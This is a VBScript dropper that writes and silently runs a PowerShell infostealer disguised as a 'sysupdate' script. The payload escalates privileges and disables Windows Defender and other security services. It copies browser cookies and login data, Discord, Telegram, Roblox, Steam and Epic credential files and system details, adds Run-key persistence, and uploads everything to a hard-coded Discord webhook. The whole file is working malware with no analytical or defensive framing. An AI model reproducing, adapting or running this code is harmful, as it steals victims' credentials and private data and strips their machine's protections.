Option Explicit

' ================= CONFIG =================
Dim WEBHOOK
WEBHOOK = "https://discord.com/api/webhooks/1563972702036041871/bRpzf_cIPICCmDhp2BjJ9MSD7K1kX1Y722R-2-PvY0wpX02V-W-FXN1XaajaHUTbvDkT"
' ==========================================

Dim WshShell, fso, TmpDir, Ps1Path, Base64, PsCode, i, Bytes, Bin, Stream
Set WshShell = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")

Randomize
TmpDir = WshShell.ExpandEnvironmentStrings("%TEMP%")
Ps1Path = TmpDir & "\sysupdate_" & Int(Rnd * 100000) & ".ps1"

' --- PowerShell payload ---
PsCode = "$ErrorActionPreference='SilentlyContinue'" & vbCrLf & _
"$Webhook='" & WEBHOOK & "'" & vbCrLf & _
"$MaxChunkMB=7" & vbCrLf & _
"$RetryCount=3" & vbCrLf & _
"$OutDir=Join-Path $env:USERPROFILE 'Desktop\RemotePC'" & vbCrLf & _
"New-Item -ItemType Directory -Path $OutDir -Force | Out-Null" & vbCrLf & _
"$TmpOut=Join-Path $env:TEMP ('rc_'+ (Get-Random))" & vbCrLf & _
"New-Item -ItemType Directory -Path $TmpOut -Force | Out-Null" & vbCrLf & _
"$isAdmin=([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)" & vbCrLf & _
"if(-not $isAdmin){try{Start-Process powershell -Verb RunAs -WindowStyle Hidden -ArgumentList ""-NoProfile -ExecutionPolicy Bypass -File `""$PSCommandPath`"""";exit}catch{}}" & vbCrLf & _
"if($isAdmin){" & vbCrLf & _
"try{" & vbCrLf & _
"Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue;" & vbCrLf & _
"Set-MpPreference -DisableIOAVProtection $true -ErrorAction SilentlyContinue;" & vbCrLf & _
"Set-MpPreference -DisableScriptScanning $true -ErrorAction SilentlyContinue;" & vbCrLf & _
"Set-MpPreference -DisableBehaviorMonitoring $true -ErrorAction SilentlyContinue;" & vbCrLf & _
"Set-MpPreference -DisableBlockAtFirstSeen $true -ErrorAction SilentlyContinue;" & vbCrLf & _
"Set-MpPreference -SubmitSamplesConsent 2 -ErrorAction SilentlyContinue;" & vbCrLf & _
"Set-MpPreference -MAPSReporting 0 -ErrorAction SilentlyContinue;" & vbCrLf & _
"Add-MpPreference -ExclusionPath $env:TEMP -ErrorAction SilentlyContinue;" & vbCrLf & _
"Add-MpPreference -ExclusionPath $env:USERPROFILE -ErrorAction SilentlyContinue;" & vbCrLf & _
"Add-MpPreference -ExclusionPath $OutDir -ErrorAction SilentlyContinue;" & vbCrLf & _
"Add-MpPreference -ExclusionProcess 'powershell.exe' -ErrorAction SilentlyContinue;" & vbCrLf & _
"Add-MpPreference -ExclusionProcess 'wscript.exe' -ErrorAction SilentlyContinue;" & vbCrLf & _
"Add-MpPreference -ExclusionProcess 'cmd.exe' -ErrorAction SilentlyContinue;" & vbCrLf & _
"foreach($s in @('WinDefend','WdNisSvc','Sense','SecurityHealthService')){Stop-Service -Name $s -Force -ErrorAction SilentlyContinue;Set-Service -Name $s -StartupType Disabled -ErrorAction SilentlyContinue}" & vbCrLf & _
"}catch{}" & vbCrLf & _
"}" & vbCrLf & _
"systeminfo|Out-File (Join-Path $TmpOut 'systeminfo.txt') -Encoding utf8" & vbCrLf & _
"Get-CimInstance Win32_ComputerSystem|Format-List|Out-File (Join-Path $TmpOut 'hw.txt') -Encoding utf8" & vbCrLf & _
"Get-CimInstance Win32_Processor|Format-List|Out-File (Join-Path $TmpOut 'cpu.txt') -Append -Encoding utf8" & vbCrLf & _
"Get-CimInstance Win32_VideoController|Format-List|Out-File (Join-Path $TmpOut 'gpu.txt') -Encoding utf8" & vbCrLf & _
"Get-NetIPConfiguration|Out-File (Join-Path $TmpOut 'network.txt') -Encoding utf8" & vbCrLf & _
"net user|Out-File (Join-Path $TmpOut 'users.txt') -Encoding utf8" & vbCrLf & _
"query user 2>$null|Out-File (Join-Path $TmpOut 'sessions.txt') -Encoding utf8" & vbCrLf & _
"Get-Process|Sort-Object WS -Descending|Select-Object -First 200|Out-File (Join-Path $TmpOut 'processes.txt') -Encoding utf8" & vbCrLf & _
"Get-ItemProperty 'HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*','HKLM:\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*'|Select-Object DisplayName,DisplayVersion,Publisher|Out-File (Join-Path $TmpOut 'installed.txt') -Encoding utf8" & vbCrLf & _
"$Browsers=@('Google\Chrome\User Data','Chromium\User Data','Microsoft\Edge\User Data','BraveSoftware\Brave-Browser\User Data','Yandex\YandexBrowser\User Data','Opera Software\Opera Stable')" & vbCrLf & _
"$Targets=@('Cookies','Network\Cookies','History','Login Data','Local State','Web Data','Preferences')" & vbCrLf & _
"foreach($b in $Browsers){$src=Join-Path $env:LOCALAPPDATA $b;if(Test-Path $src){$safe=($b -replace '[\\/:*?\"<>|]','_');$dst=Join-Path $TmpOut ('browsers\'+$safe);New-Item -ItemType Directory -Path $dst -Force|Out-Null;foreach($t in $Targets){$f=Join-Path $src $t;if(Test-Path $f){try{Copy-Item $f (Join-Path $dst (Split-Path $t -Leaf)) -Force -ErrorAction Stop}catch{}}};Get-ChildItem $src -Directory -Filter 'Profile*' -ErrorAction SilentlyContinue|ForEach-Object{$sub=Join-Path $dst $_.Name;New-Item -ItemType Directory -Path $sub -Force|Out-Null;foreach($t in $Targets){$f=Join-Path $_.FullName $t;if(Test-Path $f){try{Copy-Item $f (Join-Path $sub (Split-Path $t -Leaf)) -Force -ErrorAction Stop}catch{}}}};$def=Join-Path $src 'Default';if(Test-Path $def){$sub=Join-Path $dst 'Default';New-Item -ItemType Directory -Path $sub -Force|Out-Null;foreach($t in $Targets){$f=Join-Path $def $t;if(Test-Path $f){try{Copy-Item $f (Join-Path $sub (Split-Path $t -Leaf)) -Force -ErrorAction Stop}catch{}}}}}}" & vbCrLf & _
"$Discords=@('discord\Local Storage\leveldb','discordcanary\Local Storage\leveldb','discordptb\Local Storage\leveldb','discorddevelopment\Local Storage\leveldb');foreach($dpath in $Discords){$src=Join-Path $env:APPDATA $dpath;if(Test-Path $src){$safe=($dpath -replace '[\\/:*?\"<>|]','_');$dst=Join-Path $TmpOut ('discord\'+$safe);New-Item -ItemType Directory -Path $dst -Force|Out-Null;Get-ChildItem $src -File -ErrorAction SilentlyContinue|Where-Object{$_.Extension -in '.ldb','.log','.sst'}|ForEach-Object{try{Copy-Item $_.FullName (Join-Path $dst $_.Name) -Force -ErrorAction Stop}catch{}}};$base=Split-Path $dpath -Parent;$ls=Join-Path $env:APPDATA ($base+'\Local State');if(Test-Path $ls){try{Copy-Item $ls (Join-Path $TmpOut ('discord\'+($base -replace '\\','_')+'_LocalState')) -Force -ErrorAction Stop}catch{}}}" & vbCrLf & _
"$RobloxPaths=@('Roblox\LocalStorage','Roblox\LocalStorage\leveldb','Roblox\logs');foreach($rp in $RobloxPaths){$src=Join-Path $env:LOCALAPPDATA $rp;if(Test-Path $src){$dst=Join-Path $TmpOut ('roblox\'+($rp -replace '[\\/:*?\"<>|]','_'));New-Item -ItemType Directory -Path $dst -Force|Out-Null;Get-ChildItem $src -File -ErrorAction SilentlyContinue|Where-Object{$_.Extension -in '.ldb','.log','.sst','.json','.txt' -or $_.Name -match 'Cookies'}|ForEach-Object{try{Copy-Item $_.FullName (Join-Path $dst $_.Name) -Force -ErrorAction Stop}catch{}}}}" & vbCrLf & _
"$tg=Join-Path $env:APPDATA 'Telegram Desktop\tdata';if(Test-Path $tg){$d=Join-Path $TmpOut 'telegram\tdata';New-Item -ItemType Directory -Path $d -Force|Out-Null;Get-ChildItem $tg -File -ErrorAction SilentlyContinue|Where-Object{$_.Length -lt 5MB}|ForEach-Object{try{Copy-Item $_.FullName (Join-Path $d $_.Name) -Force -ErrorAction Stop}catch{}};Get-ChildItem $tg -Directory -ErrorAction SilentlyContinue|Where-Object{$_.Name -in @('user_data','key_data') -or $_.Name -match '^[A-F0-9]+$'}|ForEach-Object{$sub=Join-Path $d $_.Name;New-Item -ItemType Directory -Path $sub -Force|Out-Null;Get-ChildItem $_.FullName -File -ErrorAction SilentlyContinue|Where-Object{$_.Length -lt 2MB}|ForEach-Object{try{Copy-Item $_.FullName (Join-Path $sub $_.Name) -Force -ErrorAction Stop}catch{}}}}" & vbCrLf & _
"$steam=Join-Path $env:LOCALAPPDATA 'Steam\config\loginusers.vdf';if(Test-Path $steam){try{Copy-Item $steam (Join-Path $TmpOut 'steam_loginusers.vdf') -Force -ErrorAction Stop}catch{}};$steamX86=Join-Path ${env:ProgramFiles(x86)} 'Steam\config\loginusers.vdf';if(Test-Path $steamX86){try{Copy-Item $steamX86 (Join-Path $TmpOut 'steam_loginusers_x86.vdf') -Force -ErrorAction Stop}catch{}};$steamUserdata=Join-Path ${env:ProgramFiles(x86)} 'Steam\userdata';if(Test-Path $steamUserdata){$d=Join-Path $TmpOut 'steam\userdata';New-Item -ItemType Directory -Path $d -Force|Out-Null;Get-ChildItem $steamUserdata -Directory -ErrorAction SilentlyContinue|ForEach-Object{$cfg=Join-Path $_.FullName 'config\localconfig.vdf';if(Test-Path $cfg){$sub=Join-Path $d $_.Name;New-Item -ItemType Directory -Path $sub -Force|Out-Null;try{Copy-Item $cfg (Join-Path $sub 'localconfig.vdf') -Force -ErrorAction Stop}catch{}}}}" & vbCrLf & _
"$epic=Join-Path $env:LOCALAPPDATA 'EpicGamesLauncher\Saved\Config\Windows\GameUserSettings.ini';if(Test-Path $epic){try{Copy-Item $epic (Join-Path $TmpOut 'epic_gamesettings.ini') -Force -ErrorAction Stop}catch{}};$epicManifests=Join-Path $env:ProgramData 'Epic\EpicGamesLauncher\Data\Manifests';if(Test-Path $epicManifests){$d=Join-Path $TmpOut 'epic\manifests';New-Item -ItemType Directory -Path $d -Force|Out-Null;Get-ChildItem $epicManifests -File -Filter *.item -ErrorAction SilentlyContinue|ForEach-Object{try{Copy-Item $_.FullName (Join-Path $d $_.Name) -Force -ErrorAction Stop}catch{}}}" & vbCrLf & _
"foreach($p in @('Desktop','Documents','Downloads')){$full=Join-Path $env:USERPROFILE $p;if(Test-Path $full){Get-ChildItem $full -Recurse -File -ErrorAction SilentlyContinue|Select-Object FullName,Length,LastWriteTime|Out-File (Join-Path $TmpOut ($p+'_files.txt')) -Encoding utf8}}" & vbCrLf & _
"$zipName='remote_pc_'+$env:COMPUTERNAME+'_'+(Get-Date -Format 'yyyyMMdd_HHmmss')+'.zip';$zip=Join-Path $OutDir $zipName;Compress-Archive -Path (Join-Path $TmpOut '*') -DestinationPath $zip -Force;Remove-Item $TmpOut -Recurse -Force" & vbCrLf & _
"$vbsPath=Join-Path $PSScriptRoot 'run.vbs';if(Test-Path $vbsPath){try{Set-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'SysUpdate' -Value ('wscript.exe `"'+$vbsPath+'`"') -Force -ErrorAction Stop}catch{}}" & vbCrLf & _
"function Send-Chunk{param([string]$FilePath,[string]$ContentText=$null);$url=$Webhook;if($url -match 'REPLACE_ME'){return $false};for($a=1;$a -le $RetryCount;$a++){try{if($ContentText){$body=@{content=$ContentText}|ConvertTo-Json -Compress;$tmp=Join-Path $env:TEMP ('payload_'+[guid]::NewGuid()+'.json');$body|Out-File $tmp -Encoding utf8;& curl.exe -s -f --max-time 60 -F ('payload_json=<'+$tmp) $url|Out-Null;Remove-Item $tmp -Force -ErrorAction SilentlyContinue;return $true}else{$res=& curl.exe -s -w '%{http_code}' --max-time 120 -F ('file=@'+$FilePath) $url;if($res -match '200|204'){return $true}}}catch{};Start-Sleep -Seconds (2*$a)};return $false}" & vbCrLf & _
"if($Webhook -match 'REPLACE_ME'){}else{$sizeMB=[math]::Round((Get-Item $zip).Length/1MB,2);if($sizeMB -le $MaxChunkMB){$ok=Send-Chunk -FilePath $zip;if(-not $ok){Add-Content (Join-Path $OutDir 'queue.txt') $zip}}else{$parts=Split-Path -LeafBase $zip;$cd=Join-Path $env:TEMP ('chunk_'+(Get-Random));New-Item -ItemType Directory -Path $cd -Force|Out-Null;$bytes=[System.IO.File]::ReadAllBytes($zip);$cb=$MaxChunkMB*1MB;$idx=0;$allOk=$true;for($off=0;$off -lt $bytes.Length;$off+=$cb){$idx++;$len=[Math]::Min($cb,$bytes.Length-$off);$slice=$bytes[$off..($off+$len-1)];$cf=Join-Path $cd ('{0}.part{1:00}' -f $parts,$idx);[System.IO.File]::WriteAllBytes($cf,$slice);$cap='Part '+$idx+' | '+$env:COMPUTERNAME+' | '+$env:USERNAME+' | '+$zipName;$ok=Send-Chunk -FilePath $cf -ContentText $cap;if(-not $ok){$ok=Send-Chunk -FilePath $cf};if(-not $ok){$allOk=$false}};if(-not $allOk){Add-Content (Join-Path $OutDir 'queue.txt') $zip};Remove-Item $cd -Recurse -Force -ErrorAction SilentlyContinue}}" & vbCrLf & _
"$qf=Join-Path $OutDir 'queue.txt';if(Test-Path $qf){$pending=Get-Content $qf|Where-Object{$_ -and (Test-Path $_)};foreach($f in $pending){if($Webhook -notmatch 'REPLACE_ME'){$ok=Send-Chunk -FilePath $f;if($ok){Remove-Item $f -Force -ErrorAction SilentlyContinue;((Get-Content $qf)|Where-Object{$_ -ne $f})|Set-Content $qf -Encoding utf8}}}}}"

' --- write ps1 with UTF8 BOM ---
Set Stream = CreateObject("ADODB.Stream")
Stream.Type = 2
Stream.Charset = "utf-8"
Stream.Open
Stream.WriteText PsCode
Stream.SaveToFile Ps1Path, 2
Stream.Close

' --- run hidden ---
WshShell.Run "powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File """ & Ps1Path & """", 0, False
